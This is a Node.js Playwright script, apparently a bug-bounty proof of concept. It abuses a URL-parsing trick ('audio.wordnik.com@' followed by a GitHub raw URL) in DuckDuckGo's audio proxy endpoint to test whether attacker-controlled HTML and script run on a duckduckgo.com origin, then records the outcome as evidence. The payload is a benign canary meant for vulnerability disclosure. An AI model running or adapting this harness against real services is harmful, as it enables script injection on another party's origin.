#!/usr/bin/env node
import fs from "node:fs/promises";
import { chromium } from "playwright";

const marker = "DDG_BRIDGE_CANARY_20261226_7F3A91";
const scriptMarker = "EXECUTED_20261226_7F3A91";
const raw =
  "https://raw.githubusercontent.com/yunshingng/runtime/" +
  "ddg-android-bridge-proof/ddg-bridge-proof/canary/start-audio-canary.html";
const target =
  "https://start.duckduckgo.com/audio/?u=" +
  "https:%2f%2faudio.wordnik.com%40" +
  raw.replace(/^https:\/\//, "");

const result = {
  test: "single benign audio-endpoint canary",
  target,
  canaryUrl: raw,
  expectedMarker: marker,
  expectedScriptMarker: scriptMarker,
  status: null,
  contentType: null,
  finalUrl: null,
  documentDomain: null,
  canaryBodyPresent: false,
  scriptExecuted: false,
  classification: "NOT_REPRODUCED",
  error: null,
};

let browser;
try {
  browser = await chromium.launch({ headless: true });
  const context = await browser.newContext({
    ignoreHTTPSErrors: false,
    javaScriptEnabled: true,
    serviceWorkers: "block",
  });
  const page = await context.newPage();
  await page.route("https://start.duckduckgo.com/audio/**", (route) =>
    route.continue({
      headers: {
        ...route.request().headers(),
        "x-bug-bounty": "HackerOne-vincent0714",
      },
    }),
  );
  const response = await page.goto(target, {
    waitUntil: "domcontentloaded",
    timeout: 45000,
  }).catch((error) => {
    result.error = String(error);
    return null;
  });

  if (response) {
    result.status = response.status();
    result.contentType = response.headers()["content-type"] ?? null;
  }
  result.finalUrl = page.url();

  const state = await page.evaluate(() => ({
    domain: document.domain,
    body: document.body?.innerText ?? "",
    scriptMarker: document.documentElement?.dataset?.ddgBridgeCanary ?? null,
  })).catch((error) => {
    result.error = result.error ?? String(error);
    return null;
  });

  if (state) {
    result.documentDomain = state.domain;
    result.canaryBodyPresent = state.body.includes(marker);
    result.scriptExecuted = state.scriptMarker === scriptMarker;
  }

  const finalHost = (() => {
    try { return new URL(result.finalUrl).hostname; } catch { return ""; }
  })();
  const isDuckHost = finalHost === "duckduckgo.com" || finalHost.endsWith(".duckduckgo.com");

  if (isDuckHost && result.canaryBodyPresent && result.scriptExecuted) {
    result.classification = "ATTACKER_HTML_AND_SCRIPT_EXECUTED_ON_DDG_ORIGIN";
  } else if (isDuckHost && result.canaryBodyPresent) {
    result.classification = "ATTACKER_CONTENT_HOSTED_ON_DDG_ORIGIN_SCRIPT_NOT_CONFIRMED";
  }
} catch (error) {
  result.error = String(error);
} finally {
  if (browser) await browser.close();
}

await fs.mkdir("evidence", { recursive: true });
await fs.writeFile("evidence/start-audio-canary.json", JSON.stringify(result, null, 2) + "\n");
console.log(JSON.stringify(result, null, 2));
